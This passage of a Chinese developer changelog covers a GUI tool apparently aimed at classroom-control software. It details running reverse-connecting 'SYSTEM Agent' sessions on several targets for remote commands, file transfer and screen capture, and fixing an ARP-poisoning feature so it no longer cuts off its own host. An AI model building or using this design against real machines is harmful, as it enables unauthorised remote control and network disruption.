  的转发，外壳代码不必知道内部结构。

### 自检

`gui_smoke` 新增一组布局断言：

- 折叠区默认收起、点开再收起、`adv.winfo_manager()` 如实反映；
- 摘要行含「端口」「等待」；
- 取消按钮空闲时不占位、`_show_cancel` 能正确显隐；
- 页签只剩 `["命令终端", "文件浏览"]`，日志面板在 `TPanedwindow` 里且有两个 pane；
- 进度条空闲 `winfo_manager()` 为空，`xfer_start` 后出现，`xfer_done` 会安排收起。

门禁：207 模块 0 违规、`--selftest` OK、`smoke.py` ALL PASS、`gui_smoke.py` OK、22 张截图一致。

### 未在本环境验证的部分

- **分隔条位置**在真机高分屏下是否合适（82% 是按 1360x860 调的）。首次布局用的是
  `winfo_height()`，如果窗口最大化时高度变化很大，位置只在首次生效一次——想要「每次都按比例」
  就得监听 `<Configure>`，但那会跟用户手动拖动打架，所以没做。
- 折叠状态**不持久化**：关掉再打开仍是收起。要不要记住上次状态，取决于常用场景。
## 72. 多标签页 / 多选 / 拖拽（1.27.0）

### 1. 多开终端与文件浏览

页签上方新增工具条：`+ 终端` / `+ 文件浏览` / `关闭当前`，右边一行小字显示
「终端 N · 文件浏览 M」。关闭还有两条快捷方式：**中键点页签**、**右键页签菜单**
（菜单里也能直接新开）。

| 约定 | 说明 |
| --- | --- |
| 首个同类页签仍叫「命令终端」「文件浏览」 | 外壳与测试的旧入口不变，后续页签是「终端 2」「文件 3」 |
| 至少保留一个页签 | 全关掉会让整页空白，没有意义 |
| 命令回显写到**当前**终端页 | `echo()` 先找选中的终端页，找不到再退回第一个 |
| 上线时刷新**当前**文件页 | 不会再跑去刷一个未在查看的旧页签 |

多开的实际价值：排障时经常一边跑命令一边翻目录，或者同时盯两台机器；以前单例页签来回切换
会把滚动位置和当前目录重置掉。

### 2. 多选

`Treeview` 改成 `selectmode="extended"`（Ctrl 点选、Shift 连选），列表下方那行灰字实时显示
「已选 N 项（可批量下载/删除/复制，或拖到资源管理器）」。

| 操作 | 多选行为 |
| --- | --- |
| 下载 | 单个文件问「另存为」；多选或含目录时选一个目录，**逐个下载**（目录递归） |
| 删除 | 确认框只弹一次并写明项数；逐项删除，失败项汇总报出 |
| 复制到 | 逐项 `CP`，目标目录填一次 |
| 重命名 | 只处理一项（多选时明确提示），因为一次改名多个需要规则，容易出错 |
| 复制路径 | 所有选中路径按行拼接进剪贴板 |

批量操作一律「**单项失败不拖垮整批**」：每个都包了 try，最后把失败项和原因汇总显示红字。
以前一处失败就整批中断，用户不知道已经做成功了几个。

### 3. 拖拽

**拖入（真拖放）**：Windows 的 `WM_DROPFILES`。Tk 自身不处理这条消息，所以
`platform/win/dropfiles.py` 做了三件事：

1. `DragAcceptFiles(hwnd, True)` 让窗口接收拖放；
2. `SetWindowLongPtrW(hwnd, GWLP_WNDPROC, 新窗口过程)` 换掉窗口过程，收到 `WM_DROPFILES`
   时用 `DragQueryFileW` 取路径；
3. 其它消息一律 `CallWindowProcW` 交给原过程，否则整个窗口会失灵。

三个必须写对的细节：**窗口过程回调必须由模块级字典长期持有**（否则 Python 回收后是野指针，
直接崩）、取到路径后**排队回 Tk 主线程**（窗口过程里不能碰控件）、退出时**还原窗口过程**。
任何一步失败都返回 `False`，界面提示「用上传按钮」，不影响主流程。

**拖出（手势替代）**：ttk 没有 OLE 拖出能力。真正的拖出要手写 `IDropSource` + `IDataObject`
+ `DoDragDrop` 的 COM vtable（ctypes 造虚表），一旦某个方法签名写错就是**进程级崩溃**，
而本环境（Linux）完全无法验证——所以这一版没有做真 OLE 拖放。

实现的是同样直觉的手势：**按住行 → 拖离列表 → 松手**，弹目录选择后批量下载到那里。
功能上等价（把文件弄到本机），差别是没有拖动时那个半透明的文件图标。

### 自检

`gui_smoke` 新增一组断言：

- 新建终端页签后页签数与计数都 +1，标签是「终端 2」；新建文件页后当前页是它；关闭两次回到原状；
- 塞两行固定条目并选中 → `_selected_entries()` 返回 2 条、灰字含「已选 2 项」；
- 批量删除：确认只弹一次、`agent.op("RM", …)` 被调两次；
- 拖入：`_on_files_dropped([本地文件])` 走的是批量上传，`put_file` 收到的远端名正确。

过程中自己踩到的两个坑（都修了）：

| 坑 | 现象 | 原因 |
| --- | --- | --- |
| 上传改多选后测试卡死 | GUI 冒烟挂住无输出 | 代码改用 `askopenfilenames`，测试只替身了 `askopenfilename` → 弹出真对话框，无头环境永久阻塞。用 `faulthandler` 打栈定位到这行 |
| 分隔条定位无限重试 | 子页未被选中时 `after` 不停重排 | `_place_sash` 在高度不足时无条件重试，没有上限；已加 40 次上限后放弃 |

### 未在本环境验证的部分

- **拖入**：`WM_DROPFILES` 全链路只能在真 Windows 上验（本环境走退化路径）。风险点是窗口过程
  替换——如果真机上出现「窗口点不动」或闪退，多半是这里，先设 `OSEASY_NO_DND=1`
  之类开关需要新增，或记录具体现象。
- **拖出手势**：`拖离 24px` 的判定阈值是按经验给的，真机上可能太灵敏或太迟钝。
- 多标签页在「同时开 5 个终端」时的内存与刷新开销没测。

## 73. SYSTEM Agent 同时连多个目标（1.28.0）

上一版把页签做成可多开之后，反馈很快跟上一句：「标签页能开很多个，但连接还是一个」。
这句话点得很准：多开的是**窗口**，底下那套连接仍是全局单例 —— 投放第二台机器时旧会话被
停止、`agent` 引用被覆盖，想同时看两台就只能断一台再连另一台，日志与文件列表全部重来。
这一版把「连接」本身做成多份。

### 1. 为什么以前只能连一个

不是界面限制，是三处单例叠在一起，任何一处都足以卡死并发：

| 单例 | 位置 | 后果 |
| --- | --- | --- |
| 反连监听只接一个 | `AgentListener._accept` 收下第一个连接就 `return`，线程退出 | 第二台连上来也没人接 |
| 脚本 HTTP 服务 + 反连端口 | 每次投放前先把旧 `session.stop()` | 旧目标立刻失去回连通道 |
| `agent / session / 页签` | 全部挂在同一个 `AgentPanel` 上 | 新目标覆盖旧目标，页签内容跟着串 |

其中第一条是**服务端事实**而不是偷懒：一个监听套接字等一个反连，接到就该收工。想让两台
同时在线，只能是「每台一份监听」——这也正好是正确模型，不必改协议。

### 2. 改法：一个目标一份 TargetView

把「脚本 HTTP 服务 + 反连监听 + 心跳线程 + 页签集合 + 会话日志 + 进度条」打包成一个
`TargetView`（新文件 `app/gui/pages/mmpc9030/agent/targetview.py`），
`AgentPanel` 退化成只做三件事的容器：**投给谁、显示谁、断开谁**。

这样一来：

- 每个目标有自己的 `AgentSession`（自己的两个端口）与自己的 `agent` 对象，天然互不干扰；
- 每个目标有自己的心跳线程；其中一台掉线不影响另一台；
- 页签、日志、进度条、命令历史全部按目标隔离，切回去还是原样。

### 3. 界面

- 顶部投放栏保持一行：目标 / 投放 Agent / 取消 / 断开当前 / 状态 / 已获授权；
- 左侧新增「已连接目标」列表：**目标 · 状态 · 端口（脚本/反连）**。点一行切换右侧工作区，
  右键可「断开此目标 / 关闭此目标 / 全部断开」；底部两个按钮是「全部断开」「关闭目标」；
- 右侧是当前目标自己的工作区：`+ 终端` / `+ 文件浏览` / `关闭当前`、页签区、会话日志、进度条；
- 原来的「断开」一分为三，语义写清楚：

| 操作 | 影响范围 | 条目与页签 |
| --- | --- | --- |
| 断开当前 | 只断左侧选中那一台，其余继续在线 | 保留（可再点投放重连） |
| 全部断开 | 断掉所有目标 | 保留 |
| 关闭目标 | 断开并把这一台的页签/日志/服务一起收掉 | 移除 |

投放按钮**不锁**：一台在等反连的时候可以直接投下一台。选定目标空闲且地址没变时点「投放
Agent」是**重连那一台**（页签和日志留着），地址变了就新建一行。

### 4. 端口怎么分

- 自动端口：`free_port` 是真 bind 探测，前一台占着 8080 时第二台自然拿到 8081。
  截图里就是 8080/4444 与 8081/4445；
- 固定端口：若填 8080 而已被另一台占用，`free_port` 的兜底会换一个可用端口 —— 这一版
  **日志会明说**「脚本 HTTP 端口 8080 已被占用，本次改用 39411」，不让人对着自己填的端口猜
  为什么连不上；
- 上限 `AGENT_MAX_TARGETS = 8`（`config/limits.py`）：每台一条心跳线程加两个监听端口，
  再多基本是误操作。

### 5. 子页一行没改

子页只依赖注入的 host 接口，把 host 从「整个面板」换成「单个目标」之后，`cmd.py`、
`files.py`、`log.py` 里的 `host.xxx` 全部照旧：

| 接口 | 作用 |
| --- | --- |
| `alog` / `echo` | 写本目标会话日志 / 往本目标终端回显 |
| `need` / `run` | 在线检查 / 后台执行后回主线程 |
| `agent` | 当前目标的连接对象 |
| `ask` / `confirm` | 输入与确认（仍转发到面板，外部替换一处即对所有目标生效） |
| `xfer_start` / `progress` / `xfer_done` | 本目标的进度条 |

### 6. 兼容层

`AgentPanel` 上保留 `_pages` / `agent_nb` / `cmd_page` / `files_page` /
`lbl_pages` / `split` / `prog` / `lbl_xfer` / `agent` / `session` 等属性，
全部代理到**当前选中的目标**。`mmpc9030/tab.py` 的转发、`gui_smoke` 的断言、
`tools/dev/shot_agent.py` 都按这些名字取控件，因此一行都不用改。

### 7. 顺手修掉：截图右侧的黑边（随 1.28.1 发布，1.28.0 的包不含这项）

排查这一版截图时发现每张图右侧都有黑条。原因与界面无关：`ImageGrab.grab()` 抓的是整个
Xvfb 屏幕（1500x950），而窗口只有 1360x860，露出来的就是 Xvfb 的黑色根窗口。

新增 `tools/dev/shot_util.py` 的 `grab(root, path)`，按 `winfo_rootx/rooty` 与
`winfo_width/height` 裁剪到窗口本身，17 个截图脚本统一改用它；窗口未映射（宽高为 1）时
退回整屏，避免存出 1x1 的图。现在 23 张图都是 1360x860，边缘干净。

### 8. 自检

`tests/smoke.py` 新增 `test_agent_multi_target`：

- 两个 `AgentSession` 同时 start，端口集合不相交；
- 两份脚本各自可取（每台一个 HTTP 服务）；
- 两台假 Agent 分别回连，`ls` 结果各自独立（`one.txt` / `two.txt`）；
- `s1.stop()` 之后 `s2` 仍能 `ping` 与执行命令，且 `s1` 的反连端口确实已释放。

`tests/gui_smoke.py` 新增多目标段：

- 第二台上线后第一台仍是 `online`（关键：新目标不能顶掉旧目标）；
- 列表两行都显示「已连接」；
- 切换目标后 `panel.cmd_page` 跟着换，状态栏显示的是当前目标；
- `disconnect()` 只断当前那台，另一台仍在线；
- `close_current()` 后条目从 2 变 1，当前目标回到剩下的那台。

### 9. 未在本环境验证的部分

- **真机双目标**：本验证环境没有 Windows 目标，两台「目标机」都是 `fixtures/fake_agent.py`。
  回连与命令路径是真的（同一套 listener 与行协议），但「UDP 下发 → 目标机拉起脚本 → 回连」
  这条链路一次都没有在两台真机上同时跑过。
- **8 目标上限下的开销**：端口、线程、内存都没有实测。
- **拖入在多目标下**：`dropfiles` 的窗口过程替换现在会被多个文件浏览页各挂一次；Linux 走
  退化路径，真 Windows 上是否互相干扰未验证（现象会是「某一台的拖入没反应」）。退出时逐个
  还原，逻辑上不会漏。
- **窄窗口**：左侧列表固定约 300px，窗口宽度小于 1100 时右侧会偏挤（可拖分隔条缓解）。

## 74. Agent 页拆分：一个类不该扛六件事（1.28.1）

1.28.0 交付后 `tab.py` 有 764 行。它是被「多目标」逼出来的——真要把连接做成多份，
得先有个能装下六种职责的类——但**装下之后就该拆**，否则下一次改动又得在一屏里找位置。

### 1. 拆之前它干了六件事

| 职责 | 大致行数 | 现在住哪 |
| --- | --- | --- |
| 投放栏 + 折叠区 + 摘要行 | ~160 | `deployform.py` |
| 端口 / 模式 / 解释器联动 + 偏好记忆 | ~70 | `deployform.py` |
| 目标列表（Treeview + 两个按钮 + 右键菜单） | ~100 | `targetlist.py` |
| 门面转发（36 个属性 + 21 个方法） | ~95 | `facade.py`（mixin） |
| PY 探测（下发 / 回传 / 判读 / 弹窗） | ~78 | `probeui.py`（mixin） |
| 装配 + 目标编排 + 投放 | ~130 | `tab.py`（留下） |

### 2. 切法：按「谁需要改」切，不按行数切

- `DeployForm` —— 只回答一个问题：**下一台按什么参数投放**。它自己读写偏好、自己联动
  控件可用状态，面板只在投放那一刻来取一次 `profile()`；
- `TargetList` —— 只负责显示。行内容是「目标 / 状态 / 端口」，状态文字由 TargetView 决定，
  这里不判断业务；面板通过四个回调（pick / disconnect / close / disconnect_all）与它打交道；
- `CurrentTargetFacade` —— 把 `_pages` / `agent_nb` / `cmd_page` / `split` /
  `prog` / `agent` 这些老名字转发到当前目标。它是 mixin 而不是组合对象，因为那些成员
  必须**长在 AgentPanel 自己身上**——组合会变成 `panel.current.cmd_page`，所有调用点都要改；
- `ProbeMixin` —— 探测是「投放之前的一次性动作」，与连接生命周期无关，单独一层；
- `AgentPanel` —— 装配、目标编排、投放、转发。

### 3. 行数变化

| 文件 | 1.28.0 | 1.28.1 | 说明 |
| --- | --- | --- | --- |
| `tab.py` | 764 | **375** | 装配 + 编排 + 转发 |
| `deployform.py` | — | 263 | 投放配置与偏好 |
| `targetlist.py` | — | 128 | 左侧目标列表 |
| `facade.py` | — | 119 | 当前目标门面 |
| `probeui.py` | — | 90 | PY 探测 |
| `targetview.py` | 680 | 680 | 未动（单目标工作区本来就只干一件事） |

### 4. 真正的风险是「转发漏了」

拆 mixin 最容易出的事不是逻辑错，而是**某个属性忘了转发**，表现为运行时 AttributeError，
而且只有点到那一条路径才会炸。所以：

- `tests/smoke.py` 新增 `test_agent_panel_split`：`tab.py` 行数上限 420、外壳里不许再出现
  `Treeview(` / `prefs.save` / `PyProbe(bind`，五个模块各自到位，并且**36 个属性 + 21 个方法
  逐个 hasattr/callable** 检查；外壳一旦再长回去、或转发掉一个，门禁立刻红；
- `tests/gui_smoke.py` 只改了一行：`adv` 的布局断言从 `grid` 放宽到 `grid|pack`
  （DeployForm 内部改用 pack 组装），其余断言全部照原样通过——说明转发确实没漏。

### 5. 探测器仍可被测试替换

`probeui.py` 里不写死探测器：调用 `self._probe_factory()` 取实现，而 `tab.py` 仍然
`from ...probe import PyProbe` 并 re-export。回归测试里那句 `_atabmod.PyProbe = _FakeProbe`
因此继续生效，不需要改测试。

### 6. 未在本环境验证的部分

- 这次是纯结构改动，功能断言与 23 张截图都重跑了；但**不同窗口尺寸 / 系统缩放**下的布局
  （左侧列表 + 折叠区 + 工作区的相对宽度）只在 1500x950 的 xvfb、1360x860 的窗口上验证过。
- 拆分没有触及 `targetview.py`（仍是 680 行）：它只管一个目标的完整生命周期，再拆会把
  「投放—等待—心跳—断开」这条时序链切成跨文件的状态机，收益不如风险大，故留下。

## 75. 测试代码也该拆分：5027 行的 smoke.py（1.28.2）

上一轮把 `tab.py` 从 764 行拆到 375 行之后，顺着往上一看：**测试文件比被测代码还大**。
`tests/smoke.py` 有 5027 行、113 条 check 注册、109 个用例；`tests/gui_smoke.py` 有 1690 行，
19 个场景全挤在一个 `main()` 里。定位一条断言要翻半屏，评审时也没法只看一块。

### 1. 拆完的结果

| 文件 | 1.28.1 | 1.28.2 |
| --- | --- | --- |
| `tests/smoke.py` | 5027 | **178**（常量 + check() + 113 条注册） |
| `tests/gui_smoke.py` | 1690 | **58**（SCENES 元组 + 循环调用） |
| `tests/cases/` | — | 10 个用例模块 + `_shared.py`（5388 行） |
| `tests/gui/` | — | 12 个场景模块 + `_util.py`（1983 行） |

用例按领域分（一行一个模块，每块只装一个领域的断言）：

| 模块 | 行数 | 装什么 |
| --- | --- | --- |
| `protocol.py` | 240 | 9003/9030/8045 的帧、回环、回包时序、载荷上限 |
| `channels.py` | 666 | Liss 载荷、崩溃引擎、教师机发现、直播协议与播放器 |
| `catalog.py` | 227 | 命令目录、预设组合、批量目标、网段发现 |
| `patch.py` | 479 | 补丁站点、RVA 锚点、重定位、备份还原、shellcode |
| `osconfig.py` | 284 | core.conf 11 键、TeaSide.ini、MMPC 服务 |
| `arp.py` | 385 | ARP 帧、邻居表、wpcap 后端、Npcap 安装 |
| `unlock.py` | 376 | 解锁动作表、网络策略块、执行器、循环 |
| `agent.py` | 589 | 反连通道、投放会话、Python 模式、多目标并存 |
| `agent_files.py` | 561 | 文件传输、下载护栏、图标管线、远端路径 |
| `scanning.py` | 522 | 扫描缓存/模式、抓包解码/过滤/上传 |
| `gui.py` | 490 | 菜单、快捷键、DPI、悬停说明、CLI 表面 |
| `meta.py` | 455 | 架构分层、单一来源、config 包、截图新鲜度、CI 资产 |

GUI 冒烟按页签分 12 个场景：`basics`（406）、`agent_connect`（385）、`agent_files`（302）、
`capture`、`advanced`、`dpi`、`menu`、`unlock`、`other`、`arp`、`tooltips`、`mount`。

### 2. 怎么搬的：AST + 行切片，但顺序不能动

109 个用例都是「模块级、无参、彼此独立」的函数，所以可以机械搬迁：用 `ast` 取到每个
函数（连同紧邻上方的注释块）的原文，按名称映射写进目标模块；跨主题的 helper —— 假 UDP
回显、网卡挑选、挂载用例包装 —— 提到 `cases/_shared.py`。真正需要人判断的只有一件事：
**哪些块必须连在一起**。

GUI 冒烟尤其如此：某些场景会替换 `app.confirm` / `app._ask` 这类全局替身，后面的场景
就靠它们。所以只搬「连续的一段」，`SCENES` 里的先后与拆分前完全一致，一个都没有调换。

### 3. 搬出来的六个坑（都是真踩到的）

| 现象 | 原因 | 处理 |
| --- | --- | --- |
| 全部 `ModuleNotFoundError` | `sys.path.insert(...)` 是表达式不是 import，AST 迁移只搬 import | 在 `cases/__init__.py` 与 `gui/_util.py` 各铺一次 |
| 「缺少 scripts/shots.py」 | 文件从 `tests/` 下沉到 `tests/cases/`，两层 `dirname` 少了一层 | 改三层；`ROOT` 从字面量改为动态计算 |
| `NameError: _titles` | 原测试靠「同名局部变量」跨场景共享（高级页设的页签标题） | 在场景内重新取一次 |
| `NameError: _labels_of / _tkmenu` | 三个菜单 helper 定义在 basics 场景里 | 提到 `gui/_util.py` |
| `basics.py` 编译不过 | 首块边界取成了 `def main():`，把 `try:` 也搬进函数 | 起点改成 try 的第一个语句 |
| 「GUI interaction OK」打印两次 | 原 `main()` 的收尾 `print` 被切进了 mount 场景 | 从场景里删掉，只留调度器一处 |

### 4. 顺手发现一个真 bug：有条断言从写下来那天起就没跑过

`other.py` 里 R70 那段原本是取 `net_tab.agent_tab` 的 `out_text`，而 `net_tab` 根本没定义、
取到的永远是 `None`，于是 `if _out is not None` 永不成立 —— **「Agent 黑终端右键菜单必须有
「清空」」这条断言是死代码**，1.27.0 修 R70 时也就没人验到。

拆分时把它改成真正取 `app.mmpc.agent_panel.cmd_page.out_text`，立刻炸出 fake event 缺
`x_root` 的问题；补上坐标之后，这条断言现在真的在跑。

### 5. 守护：不让它再长回去

`tests/cases/meta.py` 新增 `test_test_suite_layout`：

- `smoke.py` ≤ 260 行、`gui_smoke.py` ≤ 140 行；
- `tests/cases` 与 `tests/gui` 各至少 10 个模块；
- **任何单个用例模块 ≤ 700 行** —— `agent.py`（1151 行）与 `protocol.py`（919 行）就是被这一条
  逼着再拆成两个的，规则写下去当场就有了用处；
- `gui_smoke.py` 必须保留 `SCENES` 注册表，且不许出现 `def run(` 实现（否则又会长回一个巨型 main）。

### 6. 未在本环境验证的部分

- 这次是纯结构改动：113 条 check 与 GUI 冒烟都重跑了、结果一致。但**测试总量没有变化**——
  拆分不提高覆盖率，它只让「哪条断言在哪块」变清楚。
- `tests/gui/*` 仍然需要真实 Xvfb 与 1360x860 的窗口；涉及窗口尺寸的断言没有在其它尺寸下验证。

## 76. 工作区页签改版：页签自带 ✕ 与 ＋，默认先给一屏设备信息（1.28.3）

两项界面调整：

- 新建终端 / 新建文件窗格不再作为独立按钮，改为并入页签栏：末尾「＋」弹出下拉菜单，页签标题右侧「✕」关闭；
- 连接后默认不再打开空终端，改为固定的首个「信息概览」页（显示设备信息、不可关闭）。

### 1. 改完的样子

| 位置 | 1.28.2 | 1.28.3 |
| --- | --- | --- |
| 工作区上方 | 一行独立按钮：`+ 终端` / `+ 文件浏览` / `关闭当前` + 计数 | 整行取消；计数挪到页签栏右端，灰色小字 |
| 默认页 | 命令终端 + 文件浏览（两个，都不能关） | **信息概览**（一个，固定第一个、不可关） |
| 新建页 | 点顶部按钮 | 页签栏最后一个页签右侧的 `＋` → 下拉「新建终端 / 新建文件窗格」 |
| 关页 | 点「关闭当前」，或中键点页签 | 每个页签文字右侧的 `✕`；中键、右键菜单照旧 |
| 页签容器 | `ttk.Notebook` | 自绘 `PageTabs`（页签行 + 页面栈） |
| 计数文案 | `终端 N · 文件浏览 N` | 不变（测试按它断言），只是换了位置 |

### 2. 为什么必须自绘页签条

三条都是 ttk.Notebook 的结构性限制，不是「懒得查文档」：

1. **✕ 放不进去**。ttk 的页签是主题绘制的，页签上没有子控件；常见做法是把文字写成
   `标题 ✕` 再按像素坐标猜点在左半还是右半——中英混排、DPI 缩放、字体替换下必然偏。
2. **末尾没有槽位**。Notebook 的页签条里不能塞控件，只能 `place` 一个浮层，再按
   `bbox(最后一个页签)` 跟着漂移；窗口一动、页签一增就得分支处理。
3. **每个页签的底色/强调线都不可控**。需求要「当前页一眼可辨」，而主题说了算。

自绘的代价可控：`pagetabs.py` 315 行，一个类，没有外部依赖。

### 3. PageTabs 的取舍

- **接口照 Notebook 取名**：`tabs() / tab(i, option) / index() / select() / add() / forget()`，
  另加 `page_of / entry_of / set_text / menu_labels`。9030 外壳、回归测试、截图脚本里
  原来的取法（`agent_nb.tab(i, "text")`、`agent_nb.select(page)`）一行都不用改。
- **`agent_nb` 保留成别名**：`self.agent_nb = self.page_tabs`。改名要动三处外部脚本，不值得。
- **用 tk.Frame + tk.Label，不用 ttk**：✕ 要单独绑事件、悬停要变红、选中要换底色，
  这几件 ttk 主题都会覆盖掉；代价是这块不随主题走，所以底色**现查**：
  `ttk.Style().lookup("TFrame", "background")`，vista 与 clam 给的底色不同，写死白色会
  变成「白块浮在灰底上」（第一版截图就是这样，见 §6）。
- **`＋` 是页签行的兄弟而不是页签**：新增页签 pack 进 `_holder`，`＋` 在 `_holder` 之后，
  于是「＋ 永远在最后一个页签右侧」不需要任何重排代码。
- **固定页只靠一个布尔**：`add(page, text, closable=False)`；不可关的页签连 ✕ 都不画，
  右键菜单里「关闭此页」是灰的，外壳再兜一层（`_close_page` 拒绝并写日志）。

### 4. 信息概览页：字段从哪来

没有新增任何协议，全部复用 Agent 行协议已有的两条命令：

| 字段 | 来源 |
| --- | --- |
| 主机名 / 登录身份 / 会话 ID / 操作系统 | `INFO` 应答的四段（PowerShell 与 Python 两版 Agent 格式一致） |
| 当前目录 | `PWD`（老 Agent 没有这命令就留空，不报错） |
| 目标地址 / 服务端口 / 本机地址 / 上线时刻 | 本地已知，由 `TargetView` 在投放与上线时喂进来 |

取数走 `host.run(...)`：`INFO`/`PWD` 都要过网络，放主线程会卡界面；回来再填控件。
状态由六个时刻驱动，概览页不知道连接是怎么建立的：

| 时刻 | 概览页状态 |
| --- | --- |
| 点「投放 Agent」 | `● 投放中…`（橙） |
| 服务就绪、等反连 | `● 等待反连…`（橙），并先填上目标地址/端口/本机地址 |
| 反连成功 | `● 已连接 <握手串>`（绿）+ 自动读 INFO/PWD + 填上线时刻 |
| 心跳失败 | `● 连接已断开`（灰），**保留**最后一次读到的信息 |
| 投放失败 / 反连超时 / 取消 / 主动断开 | 对应灰/红状态，同样保留旧值 |

右上角「刷新信息」可随时重读；未连接时只提示「先投放」，不发请求。

### 5. 默认页变了，连带必须改的三件事

1. **`cmd_page` / `files_page` 从「必有」变成「可能为 None」**。外壳与外部脚本一直按这两个
   名字取控件（`out_text`、`v_cmd`、`v_remote_path`…），直接 None 会炸。加了一层
   `ensure_page(kind)`：取该类页签的第一个，一个都没有就补一个。9030 页那 27 处转发
   从 `.cmd_page.X` 改成 `.ensure_page("cmd").X`——取一次控件就多一个页签，比抛
   `AttributeError` 好，而且这时候用户确实是要用它。
2. **文件页「第一次露脸时列一次目录」**。原先靠「建页时就 refresh」；现在页可能晚建、
   也可能建好了但还没列过。改为 `_on_page_selected` + `_loaded_files` 记账；每次上线把
   标记清掉（重连后目录内容可能已经变了），再由当前页决定是否重列。
3. **`echo()` 没有终端时不能静默**。文件操作的「下载完成/删除失败」原来只往终端追加，
   默认不开终端后这些回显会消失；现在回落到会话日志。

### 6. 六个坑（都是跑出来才发现的）

| 现象 | 原因 | 处理 |
| --- | --- | --- |
| 概览页缩在页面中间，四周留大片空白 | `page.grid()` 不带 row/column/sticky → 落到默认单元格且不拉伸 | 显式 `grid(row=0, column=0, sticky="nsew")` |
| 选中页签是一块白，和下面页面断开 | 选中底色写死白色 | 现查主题 `TFrame` 底色 |
| 关掉最后一个额外页签时 `IndexError` | 概览页没登记进 `_pages`，接替者数组取空 | 概览页也进 `_pages`（`kind="overview"`），它是第 0 项、天然兜底 |
| smoke 报 `AgentPanel has no attribute '_close_page'` | 守护列表里混进了只有 `TargetView` 才有的方法 | 只留门面上真有的 `ensure_page` |
| 连接后文件列表是空的 | 页按需创建，但「取控件」时才建，建完还没列 | `ensure_page` 对「已在但没列过」的页补一次 |
| 测试里点 `✕` 没反应，页签纹丝不动 | 场景没有切到 Agent 页，页签栏未映射，Tk 对未映射窗口生成的鼠标事件直接丢弃 | 断言前先 `app.nb.select(atab)` + `atab.nb.select(atab.agent_tab)` 再点 |

另外顺手补了一处：`CurrentTargetFacade._close_current` 原来没有 `return`，「固定页被拒绝」
这个信号在面板层直接丢了——测试要断言返回值才发现。

### 7. 守护

- `test_agent_tabbar_ui`：`targetview.py` 不许再出现 `ttk.Notebook(`、不许有 `tab_tools`、
  不许默认 `_new_page("cmd")`、必须标 `closable=False`；`pagetabs.py` 必须有 ✕/＋/菜单三件套；
  三个模块各自的行数上限（315 / 213 / 715）。
- GUI 断言（`tests/gui/agent_connect.py`）：默认只有「信息概览」、`closable` 为 False、
  关它返回 False 且页签数不变、`＋` 菜单文字为「新建终端 / 新建文件窗格」、新开的终端带 ✕
  且能关掉、计数回到 `终端 0 · 文件浏览 0`。**这些断言必须在打开任何终端/文件页之前跑**，
  否则页签数已经不是默认状态了。
- `tests/gui/agent_files.py`：多开/关闭/计数、以及「切到哪台就看哪台的页签」。

### 8. 未在本环境验证的部分

- **vista 主题下的观感**：截图全部在 Linux/Xvfb 的 clam 主题下拍。页签条用 tk 控件自绘，
  不随主题变化，但「选中页签底色」是运行时查表，Windows 上会取到 vista 的 `TFrame` 底色，
  与 clam 下的灰不同——观感需要真机确认。
- **页签很多时的换行**：现在不换行也不滚动，超过可用宽度会被父框裁掉（含末尾的 ＋）。
- **拖动排序、双击页签栏空白处新建**：本版未实现，需求里也没有。
- **老 Agent 的 INFO 少于四段**：只做了长度保护（缺的字段显示 `—`），没有在真机上制造过。

## 77. 概览页加远程桌面实拍 + ARP 把自己也断网的真机 bug（1.28.4）

两项输入：

- 概览页增加远程主机实时截图；
- ARP「双向」场景下本机自身也断网（定位见 [`docs/ROADMAP.md`](docs/ROADMAP.md) 第 1 条）。

（主题自绘那条方案已单独记进 [`docs/ROADMAP.md`](docs/ROADMAP.md) 第 1 条，这里不再展开。）

### 1. 远程桌面：连上就抓一张

概览页多出第三栏「远程桌面」，复用 Agent 行协议**已有**的 `SHOT` 命令，不新增通道：

| 事项 | 做法 |
| --- | --- |
| 什么时候抓 | 反连成功（`_on_online`）自动抓一次；也可点「抓屏」重抓 |
| 存哪 | 只存在内存里的 `PhotoImage`，**不落盘**（要存文件的用文件窗格的「截图」按钮，职责不重叠） |
| 缩放 | 超过 `300×200` 按整数倍 `subsample`，信息行显示「1920x1080 · 214.3 KB（缩到 1/7）」 |
| 失败 | 红字写进信息行 + 会话日志（目标机锁定屏幕、Agent 被杀、PNG 解码失败都走这条） |
| 断开 | **保留最后一帧**，只把提示语改成「已断开：下面是最后一次抓到的画面」 |

为什么用 `tk.PhotoImage(data=...)`：Tk 8.6 原生认 PNG，不需要 Pillow —— 项目里 Pillow 始终是
可选依赖，界面不能因为它缺失而崩。

### 2. ARP：为什么「断目标」会把自己也断掉

根因在 `domain/arp_plan.py` 的受害机过滤：

| | 1.28.3 及以前 | 1.28.4 |
| --- | --- | --- |
| 排除本机 | `if my_ip and ip == my_ip`：**只比一个** IP，且 `my_ip` 为空时**完全不排除** | `local_ips` 集合（本机全部网卡地址 + `127.0.0.1`），任一命中就跳过 |
| 后果 | 受害机列表里只要混进本机地址（扫描把本机塞进来、或多网卡的另一个地址），投毒帧「网关在本机」会被**自己的网卡**收下 → 本机 ARP 表把网关指到本机 MAC → 本机再也发不出去 | 直接剔除并警告 |
| 冒充本机 | `spoof_ip == my_ip` 才拒绝 | `spoof_ip in local_ips` 拒绝（另一块网卡也算本机） |

**为什么症状是「目标断了，本机也断了」**：`both` 场景的正向帧是「网关 IP 在本机 MAC 上」，
发给受害机；一旦受害机列表里包含本机地址，这一帧就发给了自己 —— 交换机按 MAC 表把它送到本机
网卡，本机协议栈当成一条合法 ARP 应答收下，于是自己的网关条目被改写。这跟「路由/转发」无关，
是纯粹的**自中毒**。

修复分三层（少一层都可能被以后的改动绕过）：

1. **过滤**：`build()` 里构造 `local_ips`，受害机命中即跳过并写警告；
2. **双保险**：`dirs` 循环里再判一次（防止以后加新方向时漏掉）；
3. **最后闸**：计划成型后如果仍有 `victim_ip` 落在本机地址，直接 `problems` + **清空 dirs**，
   宁可什么都不发。

调用侧同步：GUI 的 `context()` 与 CLI 的 `_context()` 都从 `ARP.ifaces()` 取**全部**网卡地址传入
`local_ips`。

### 3. 已经中毒的机器怎么立刻恢复

工具只能阻止下一次，救不了已经被改写的本机 ARP 表。手工恢复（把 IP 换回真实网关）：

```bat
arp -d 192.168.1.1
netsh interface ip delete neighbors "以太网" 192.168.1.1
```

顺序建议：先删条目，再等交换机侧缓存过期（1~5 分钟）；仍不通就禁用再启用网卡（会立刻重发 ARP）。
这条操作已作为「本机恢复命令」记进 `docs/ROADMAP.md` 第 5 条，后续做成界面上一行可复制的命令。

### 4. 测试

- 新增 `test_arp_self_poison_guard`：本机两块网卡 + 一台第三方受害机，断言只剩第三方、
  只剩「一台 × 双向」两个方向；`local_ips` 缺失（老调用点）时 `my_ip` 仍必须被排除；
